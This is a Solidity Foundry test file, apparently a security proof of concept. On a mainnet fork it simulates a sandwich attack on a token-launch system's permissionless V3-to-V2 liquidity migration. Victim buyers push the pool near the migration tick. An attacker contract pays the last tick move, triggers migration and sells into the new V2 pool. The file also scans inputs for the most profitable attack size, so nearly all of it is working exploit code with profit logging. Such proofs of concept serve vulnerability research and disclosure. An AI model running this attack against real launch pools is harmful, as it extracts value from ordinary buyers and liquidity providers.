// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.24;

import { Test } from "forge-std/Test.sol";

import { IUniswapV3Factory } from "@v3-core/interfaces/IUniswapV3Factory.sol";
import { IUniswapV3Pool } from "@v3-core/interfaces/IUniswapV3Pool.sol";
import { ISwapRouter } from "@v3-periphery/interfaces/ISwapRouter.sol";
import { TickMath } from "@v4-core/libraries/TickMath.sol";

import { Airlock, CreateParams, ModuleState } from "src/Airlock.sol";
import { TopUpDistributor } from "src/TopUpDistributor.sol";
import { GovernanceFactory } from "src/governance/GovernanceFactory.sol";
import {
    InitData as V3InitData,
    LockableUniswapV3Initializer,
    PoolStatus as V3PoolStatus
} from "src/initializers/LockableUniswapV3Initializer.sol";
import { IGovernanceFactory } from "src/interfaces/IGovernanceFactory.sol";
import { ILiquidityMigrator } from "src/interfaces/ILiquidityMigrator.sol";
import { IPoolInitializer } from "src/interfaces/IPoolInitializer.sol";
import { ITokenFactory } from "src/interfaces/ITokenFactory.sol";
import { IUniswapV2Factory } from "src/interfaces/IUniswapV2Factory.sol";
import { IUniswapV2Router02 } from "src/interfaces/IUniswapV2Router02.sol";
import { UniswapV2MigratorSplit } from "src/migrators/UniswapV2MigratorSplit.sol";
import { DopplerERC20V1Factory } from "src/tokens/DopplerERC20V1Factory.sol";
import { BeneficiaryData } from "src/types/BeneficiaryData.sol";

import { dopplerERC20V1FactoryData, predictDopplerERC20V1Address } from "test/shared/DopplerERC20V1FactoryHelper.sol";

import {
    UNISWAP_V2_FACTORY_MAINNET,
    UNISWAP_V2_ROUTER_MAINNET,
    UNISWAP_V3_FACTORY_MAINNET,
    UNISWAP_V3_ROUTER_MAINNET,
    WETH_MAINNET
} from "test/shared/Addresses.sol";

interface IERC20Minimal {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
}

interface IWETH9 is IERC20Minimal {
    function deposit() external payable;
}

interface IUniswapV2PairMinimal {
    function token0() external view returns (address);
    function token1() external view returns (address);
    function getReserves() external view returns (uint112 reserve0, uint112 reserve1, uint32 blockTimestampLast);
}

contract SwapActor {
    address public immutable weth;
    address public immutable v3Router;
    address public immutable v2Router;

    constructor(address _weth, address _v3Router, address _v2Router) {
        weth = _weth;
        v3Router = _v3Router;
        v2Router = _v2Router;
    }

    receive() external payable { }

    function wrapETH() external payable {
        IWETH9(weth).deposit{ value: msg.value }();
    }

    function buyAssetToMoveTick(
        address asset,
        uint24 fee,
        bool isToken0,
        int24 targetTick,
        int24 tickSpacing,
        uint256 amountIn
    ) public returns (uint256 assetOut) {
        IERC20Minimal(weth).approve(v3Router, type(uint256).max);

        int24 limitTick = isToken0 ? targetTick + tickSpacing : targetTick - tickSpacing;

        assetOut = ISwapRouter(v3Router)
            .exactInputSingle(
                ISwapRouter.ExactInputSingleParams({
                tokenIn: weth,
                tokenOut: asset,
                fee: fee,
                recipient: address(this),
                deadline: block.timestamp,
                amountIn: amountIn,
                amountOutMinimum: 0,
                sqrtPriceLimitX96: TickMath.getSqrtPriceAtTick(limitTick)
            })
            );
    }

    function sellAllAssetToV2(address asset) public returns (uint256 wethOut) {
        uint256 assetBalance = IERC20Minimal(asset).balanceOf(address(this));
        IERC20Minimal(asset).approve(v2Router, type(uint256).max);

        address[] memory path = new address[](2);
        path[0] = asset;
        path[1] = weth;

        uint256 wethBefore = IERC20Minimal(weth).balanceOf(address(this));

        IUniswapV2Router02(v2Router).swapExactTokensForTokens(assetBalance, 0, path, address(this), block.timestamp);

        uint256 wethAfter = IERC20Minimal(weth).balanceOf(address(this));
        wethOut = wethAfter - wethBefore;
    }
}

contract V3VictimPrefillMigrationSandwichPoC is Test {
    Airlock internal airlock;
    DopplerERC20V1Factory internal tokenFactory;
    GovernanceFactory internal governanceFactory;
    LockableUniswapV3Initializer internal initializer;
    TopUpDistributor internal topUpDistributor;
    UniswapV2MigratorSplit internal v2Migrator;

    uint256 internal constant WAD = 1e18;

    // Best practical candidate:
    // low V3 fee, wide enough price range, victim prefill, attacker only tips final move.
    uint24 internal constant V3_FEE = 100;

    // Best practical edge:
    // fee 100 => tickSpacing 1
    // only 60 ticks from start to migration
    int24 internal constant TICK_LOWER = -60;
    int24 internal constant TICK_UPPER = 0;

    // Victim/organic buyer moves the pool almost to migration,
    // but not enough to migrate.
    int24 internal constant ORGANIC_PREFILL_TARGET = -59;

    // Small but non-dust launch.
    // Not artificial 0.001 token, but still attack-friendly.
    uint256 internal constant INITIAL_SUPPLY = 10 ether;
    uint256 internal constant TOKENS_ON_CURVE = 10 ether;

    // 50% sale share:
    // enough sold-side liquidity for organic buyers,
    // enough remaining liquidity for V2 migration.
    uint256 internal constant MAX_SHARE_TO_BE_SOLD = 500_000_000_000_000_000; // 50%

    // Organic buyers provide the big funding.
    // Attacker only pays final one tick.
    uint256 internal constant ORGANIC_BUYER_CAPITAL = 50 ether;
    uint256 internal constant ATTACKER_CAPITAL = 5 ether;

    struct SetupData {
        address asset;
        address v3Pool;
        address v2Pool;
        int24 tickBefore;
        int24 farTick;
        bool isToken0;
        uint24 fee;
        int24 tickSpacing;
    }

    struct CandidateResult {
        bool ok;
        uint256 input;
        uint256 assetBought;
        uint256 wethOut;
        int256 pnl;
        int24 tickAfter;
    }

    function setUp() public {
        vm.createSelectFork(vm.envString("ETH_MAINNET_RPC_URL"), 21_093_509);

        airlock = new Airlock(address(this));
        tokenFactory = new DopplerERC20V1Factory(address(airlock));
        governanceFactory = new GovernanceFactory(address(airlock));

        initializer = new LockableUniswapV3Initializer(address(airlock), IUniswapV3Factory(UNISWAP_V3_FACTORY_MAINNET));

        topUpDistributor = new TopUpDistributor(address(airlock));

        v2Migrator = new UniswapV2MigratorSplit(
            address(airlock), IUniswapV2Factory(UNISWAP_V2_FACTORY_MAINNET), topUpDistributor, WETH_MAINNET
        );

        address[] memory modules = new address[](4);
        modules[0] = address(tokenFactory);
        modules[1] = address(governanceFactory);
        modules[2] = address(initializer);
        modules[3] = address(v2Migrator);

        ModuleState[] memory states = new ModuleState[](4);
        states[0] = ModuleState.TokenFactory;
        states[1] = ModuleState.GovernanceFactory;
        states[2] = ModuleState.PoolInitializer;
        states[3] = ModuleState.LiquidityMigrator;

        airlock.setModuleState(modules, states);
    }

    function test_victimPrefillMigrationSandwich_realPath() public {
        SetupData memory d = _createPool();

        emit log_string("========== SETUP ==========");
        emit log_named_address("asset", d.asset);
        emit log_named_address("v3Pool", d.v3Pool);
        emit log_named_address("v2Pool", d.v2Pool);
        emit log_named_int("tickBefore", d.tickBefore);
        emit log_named_int("organicPrefillTarget", ORGANIC_PREFILL_TARGET);
        emit log_named_int("farTick", d.farTick);
        emit log_named_string("assetIsToken0", d.isToken0 ? "true" : "false");
        emit log_named_uint("fee", d.fee);
        emit log_named_int("tickSpacing", d.tickSpacing);
        emit log_named_decimal_uint("maxShareToBeSold", MAX_SHARE_TO_BE_SOLD, 18);

        // This PoC is intentionally built around asset being token1:
        // WETH -> asset pushes tick downward toward farTick.
        require(!d.isToken0, "salt produced asset token0; change salt finder/start");

        SwapActor organicBuyer = new SwapActor(WETH_MAINNET, UNISWAP_V3_ROUTER_MAINNET, UNISWAP_V2_ROUTER_MAINNET);

        SwapActor attacker = new SwapActor(WETH_MAINNET, UNISWAP_V3_ROUTER_MAINNET, UNISWAP_V2_ROUTER_MAINNET);

        vm.deal(address(organicBuyer), ORGANIC_BUYER_CAPITAL);
        organicBuyer.wrapETH{ value: ORGANIC_BUYER_CAPITAL }();

        vm.deal(address(attacker), ATTACKER_CAPITAL);
        attacker.wrapETH{ value: ATTACKER_CAPITAL }();

        // Step 1: organic/victim buyers push sale close to migration, but not across farTick.
        uint256 organicInput =
            _findMinimumInputToReachTick(organicBuyer, d, ORGANIC_PREFILL_TARGET, ORGANIC_BUYER_CAPITAL);

        organicBuyer.buyAssetToMoveTick(d.asset, d.fee, d.isToken0, ORGANIC_PREFILL_TARGET, d.tickSpacing, organicInput);

        (, int24 tickAfterOrganic,,,,,) = IUniswapV3Pool(d.v3Pool).slot0();

        emit log_string("========== ORGANIC PREFILL ==========");
        emit log_named_decimal_uint("organicInput_WETH_not_attacker_cost", organicInput, 18);
        emit log_named_int("tickAfterOrganic", tickAfterOrganic);

        // Still not migratable before attacker tip.
        vm.expectRevert();
        airlock.migrate(d.asset);

        // Step 2: attacker only pays the final move to cross farTick.
        uint256 attackerStartWeth = IERC20Minimal(WETH_MAINNET).balanceOf(address(attacker));

        uint256 attackerInput = _findMinimumInputToReachTick(attacker, d, d.farTick, ATTACKER_CAPITAL);

        uint256 attackerAssetBought =
            attacker.buyAssetToMoveTick(d.asset, d.fee, d.isToken0, d.farTick, d.tickSpacing, attackerInput);

        uint256 attackerWethAfterBuy = IERC20Minimal(WETH_MAINNET).balanceOf(address(attacker));

        (, int24 tickAfterAttack,,,,,) = IUniswapV3Pool(d.v3Pool).slot0();

        emit log_string("========== ATTACKER TIP ==========");
        emit log_named_decimal_uint("attackerMinimumInput_WETH", attackerInput, 18);
        emit log_named_decimal_uint("attackerActualWethSpent", attackerStartWeth - attackerWethAfterBuy, 18);
        emit log_named_decimal_uint("attackerAssetBought", attackerAssetBought, 18);
        emit log_named_int("tickAfterAttack", tickAfterAttack);

        require(tickAfterAttack <= d.farTick, "attacker did not reach farTick");

        // Step 3: permissionless migration.
        airlock.migrate(d.asset);

        emit log_string("========== V2 AFTER MIGRATION ==========");
        _logV2Reserves(d.v2Pool);

        // Step 4: attacker dumps only his acquired asset into V2.
        uint256 wethOut = attacker.sellAllAssetToV2(d.asset);

        uint256 attackerEndWeth = IERC20Minimal(WETH_MAINNET).balanceOf(address(attacker));
        uint256 attackerEndAsset = IERC20Minimal(d.asset).balanceOf(address(attacker));

        int256 pnl = int256(attackerEndWeth) - int256(attackerStartWeth);

        emit log_string("========== FINAL PNL ==========");
        emit log_named_decimal_uint("wethOutFromV2Sell", wethOut, 18);
        emit log_named_decimal_uint("attackerStartWETH", attackerStartWeth, 18);
        emit log_named_decimal_uint("attackerEndWETH", attackerEndWeth, 18);
        emit log_named_uint("attackerEndAsset_raw", attackerEndAsset);
        emit log_named_int("FINAL_PNL_RAW", pnl);

        if (pnl > 0) {
            emit log_named_string("PROFITABLE", "YES");
            emit log_named_decimal_uint("profit_WETH", uint256(pnl), 18);
        } else {
            emit log_named_string("PROFITABLE", "NO");
            emit log_named_decimal_uint("loss_WETH", uint256(-pnl), 18);
        }

        assertEq(attackerEndAsset, 0, "attacker should sell all acquired asset");
    }

    function _createPool() internal returns (SetupData memory d) {
        int24 tickSpacing = IUniswapV3Factory(UNISWAP_V3_FACTORY_MAINNET).feeAmountTickSpacing(V3_FEE);
        require(tickSpacing == 1, "fee 100 not enabled or wrong spacing");

        bytes32 salt = _findSaltForAssetToken1(999_999);

        address predictedAsset = predictDopplerERC20V1Address(tokenFactory, salt);
        require(predictedAsset > WETH_MAINNET, "asset must be token1 for this targeted PoC");

        CreateParams memory params = CreateParams({
            initialSupply: INITIAL_SUPPLY,
            numTokensToSell: TOKENS_ON_CURVE,
            numeraire: WETH_MAINNET,
            tokenFactory: ITokenFactory(tokenFactory),
            tokenFactoryData: dopplerERC20V1FactoryData(
                "Victim Prefill PoC", "VPF", "TOKEN_URI", 0, 0, address(0), new address[](0)
            ),
            governanceFactory: IGovernanceFactory(governanceFactory),
            governanceFactoryData: abi.encode("Victim Prefill PoC", 7200, 50_400, 0),
            poolInitializer: IPoolInitializer(initializer),
            poolInitializerData: abi.encode(
                V3InitData({
                    fee: V3_FEE,
                    tickLower: TICK_LOWER,
                    tickUpper: TICK_UPPER,
                    numPositions: 1,
                    maxShareToBeSold: MAX_SHARE_TO_BE_SOLD,
                    beneficiaries: new BeneficiaryData[](0)
                })
            ),
            liquidityMigrator: ILiquidityMigrator(v2Migrator),
            liquidityMigratorData: abi.encode(address(0), uint256(0)),
            integrator: address(0),
            salt: salt
        });

        (address asset, address v3Pool,,,) = airlock.create(params);
        require(asset == predictedAsset, "asset mismatch");

        address v2Pool = IUniswapV2Factory(UNISWAP_V2_FACTORY_MAINNET).getPair(asset, WETH_MAINNET);
        require(v2Pool != address(0), "v2 pool not created");

        (, int24 tickBefore,,,,,) = IUniswapV3Pool(v3Pool).slot0();

        (address stateAsset, address stateNumeraire, int24 tickLower, int24 tickUpper,,, V3PoolStatus status) =
            initializer.getState(v3Pool);

        require(stateAsset == asset, "bad state asset");
        require(stateNumeraire == WETH_MAINNET, "bad state numeraire");
        require(status == V3PoolStatus.Initialized, "pool not initialized");

        bool isToken0 = asset == IUniswapV3Pool(v3Pool).token0();
        int24 farTick = isToken0 ? tickUpper : tickLower;

        d = SetupData({
            asset: asset,
            v3Pool: v3Pool,
            v2Pool: v2Pool,
            tickBefore: tickBefore,
            farTick: farTick,
            isToken0: isToken0,
            fee: V3_FEE,
            tickSpacing: tickSpacing
        });
    }

    function _findSaltForAssetToken1(uint256 start) internal view returns (bytes32) {
        for (uint256 i; i < 10_000; ++i) {
            bytes32 salt = bytes32(start + i);
            address predicted = predictDopplerERC20V1Address(tokenFactory, salt);

            if (predicted > WETH_MAINNET) {
                return salt;
            }
        }

        revert("no token1 salt found");
    }

    function _findMinimumInputToReachTick(
        SwapActor actor,
        SetupData memory d,
        int24 targetTick,
        uint256 maxCapital
    ) internal returns (uint256 minimumInput) {
        uint256 high = 1 wei;

        for (uint256 i; i < 128; ++i) {
            if (_reachesTick(actor, d, targetTick, high)) {
                break;
            }

            require(high <= maxCapital / 2, "maxCapital too low for target tick");
            high *= 2;
        }

        uint256 low = 1;

        for (uint256 i; i < 72; ++i) {
            uint256 mid = (low + high) / 2;

            if (_reachesTick(actor, d, targetTick, mid)) {
                high = mid;
            } else {
                low = mid + 1;
            }
        }

        minimumInput = high;
    }

    function _reachesTick(
        SwapActor actor,
        SetupData memory d,
        int24 targetTick,
        uint256 amountIn
    ) internal returns (bool) {
        uint256 snap = vm.snapshotState();

        try actor.buyAssetToMoveTick(d.asset, d.fee, d.isToken0, targetTick, d.tickSpacing, amountIn) {
            (, int24 tickAfter,,,,,) = IUniswapV3Pool(d.v3Pool).slot0();

            vm.revertToState(snap);

            if (d.isToken0) {
                return tickAfter >= targetTick;
            } else {
                return tickAfter <= targetTick;
            }
        } catch {
            vm.revertToState(snap);
            return false;
        }
    }

    function _logV2Reserves(address v2Pool) internal {
        IUniswapV2PairMinimal pair = IUniswapV2PairMinimal(v2Pool);

        (uint112 reserve0, uint112 reserve1,) = pair.getReserves();

        emit log_named_address("v2Token0", pair.token0());
        emit log_named_address("v2Token1", pair.token1());
        emit log_named_decimal_uint("v2Reserve0", uint256(reserve0), 18);
        emit log_named_decimal_uint("v2Reserve1", uint256(reserve1), 18);
    }

    function test_victimPrefill_scanAttackerInputForBestPnL() public {
        SetupData memory d = _createPool();

        require(!d.isToken0, "salt produced asset token0; change salt finder/start");

        _doOrganicPrefill(d);

        SwapActor tempAttacker = _newFundedActor(ATTACKER_CAPITAL);

        uint256 minInput = _findMinimumInputToReachTick(tempAttacker, d, d.farTick, ATTACKER_CAPITAL);

        emit log_string("========== MIN ATTACKER INPUT ==========");
        emit log_named_decimal_uint("minimumAttackerInput_WETH", minInput, 18);

        uint256[10] memory multipliers = [
            uint256(1e18),
            uint256(12e17),
            uint256(15e17),
            uint256(2e18),
            uint256(3e18),
            uint256(5e18),
            uint256(8e18),
            uint256(10e18),
            uint256(15e18),
            uint256(20e18)
        ];

        int256 bestPnl = type(int256).min;
        uint256 bestInput;
        uint256 bestWethOut;

        for (uint256 i; i < multipliers.length; ++i) {
            uint256 candidateInput = minInput * multipliers[i] / 1e18;

            if (candidateInput > ATTACKER_CAPITAL) {
                continue;
            }

            CandidateResult memory r = _evaluateCandidate(d, candidateInput);

            if (!r.ok) {
                continue;
            }

            emit log_string("========== ATTACKER INPUT CANDIDATE ==========");
            emit log_named_decimal_uint("multiplier", multipliers[i], 18);
            emit log_named_decimal_uint("attackerInput_WETH", r.input, 18);
            emit log_named_decimal_uint("attackerAssetBought", r.assetBought, 18);
            emit log_named_int("tickAfterAttack", r.tickAfter);
            emit log_named_decimal_uint("wethOut", r.wethOut, 18);
            emit log_named_int("pnl_raw", r.pnl);

            if (r.pnl > 0) {
                emit log_named_string("PROFITABLE_CANDIDATE", "YES");
                emit log_named_decimal_uint("profit_WETH", uint256(r.pnl), 18);
            } else {
                emit log_named_string("PROFITABLE_CANDIDATE", "NO");
                emit log_named_decimal_uint("loss_WETH", uint256(-r.pnl), 18);
            }

            if (r.pnl > bestPnl) {
                bestPnl = r.pnl;
                bestInput = r.input;
                bestWethOut = r.wethOut;
            }
        }

        emit log_string("========== BEST OBSERVED ==========");
        emit log_named_decimal_uint("bestInput_WETH", bestInput, 18);
        emit log_named_decimal_uint("bestWethOut_WETH", bestWethOut, 18);
        emit log_named_int("bestPnl_raw", bestPnl);

        if (bestPnl > 0) {
            emit log_named_string("BEST_PROFITABLE", "YES");
            emit log_named_decimal_uint("bestProfit_WETH", uint256(bestPnl), 18);
        } else {
            emit log_named_string("BEST_PROFITABLE", "NO");
            emit log_named_decimal_uint("bestLoss_WETH", uint256(-bestPnl), 18);
        }
    }

    function _doOrganicPrefill(SetupData memory d) internal {
        SwapActor organicBuyer = _newFundedActor(ORGANIC_BUYER_CAPITAL);

        uint256 organicInput =
            _findMinimumInputToReachTick(organicBuyer, d, ORGANIC_PREFILL_TARGET, ORGANIC_BUYER_CAPITAL);

        organicBuyer.buyAssetToMoveTick(d.asset, d.fee, d.isToken0, ORGANIC_PREFILL_TARGET, d.tickSpacing, organicInput);

        (, int24 tickAfterOrganic,,,,,) = IUniswapV3Pool(d.v3Pool).slot0();

        emit log_string("========== ORGANIC PREFILL DONE ==========");
        emit log_named_decimal_uint("organicInput_WETH_not_attacker_cost", organicInput, 18);
        emit log_named_int("tickAfterOrganic", tickAfterOrganic);
    }

    function _evaluateCandidate(SetupData memory d, uint256 attackerInput) internal returns (CandidateResult memory r) {
        uint256 snap = vm.snapshotState();

        SwapActor attacker = _newFundedActor(ATTACKER_CAPITAL);

        uint256 attackerStartWeth = IERC20Minimal(WETH_MAINNET).balanceOf(address(attacker));

        try attacker.buyAssetToMoveTick(d.asset, d.fee, d.isToken0, d.farTick, d.tickSpacing, attackerInput) returns (
            uint256 assetBought
        ) {
            (, int24 tickAfterAttack,,,,,) = IUniswapV3Pool(d.v3Pool).slot0();

            if (!d.isToken0 && tickAfterAttack > d.farTick) {
                vm.revertToState(snap);
                return r;
            }

            if (d.isToken0 && tickAfterAttack < d.farTick) {
                vm.revertToState(snap);
                return r;
            }

            airlock.migrate(d.asset);

            uint256 wethOut = attacker.sellAllAssetToV2(d.asset);
            uint256 attackerEndWeth = IERC20Minimal(WETH_MAINNET).balanceOf(address(attacker));

            r = CandidateResult({
                ok: true,
                input: attackerInput,
                assetBought: assetBought,
                wethOut: wethOut,
                pnl: int256(attackerEndWeth) - int256(attackerStartWeth),
                tickAfter: tickAfterAttack
            });

            vm.revertToState(snap);
            return r;
        } catch {
            vm.revertToState(snap);
            return r;
        }
    }

    function _newFundedActor(uint256 amount) internal returns (SwapActor actor) {
        actor = new SwapActor(WETH_MAINNET, UNISWAP_V3_ROUTER_MAINNET, UNISWAP_V2_ROUTER_MAINNET);

        vm.deal(address(actor), amount);
        actor.wrapETH{ value: amount }();
    }

    function newTempAttacker() internal returns (SwapActor attacker) {
        attacker = new SwapActor(WETH_MAINNET, UNISWAP_V3_ROUTER_MAINNET, UNISWAP_V2_ROUTER_MAINNET);

        vm.deal(address(attacker), ATTACKER_CAPITAL);
        attacker.wrapETH{ value: ATTACKER_CAPITAL }();
    }
}
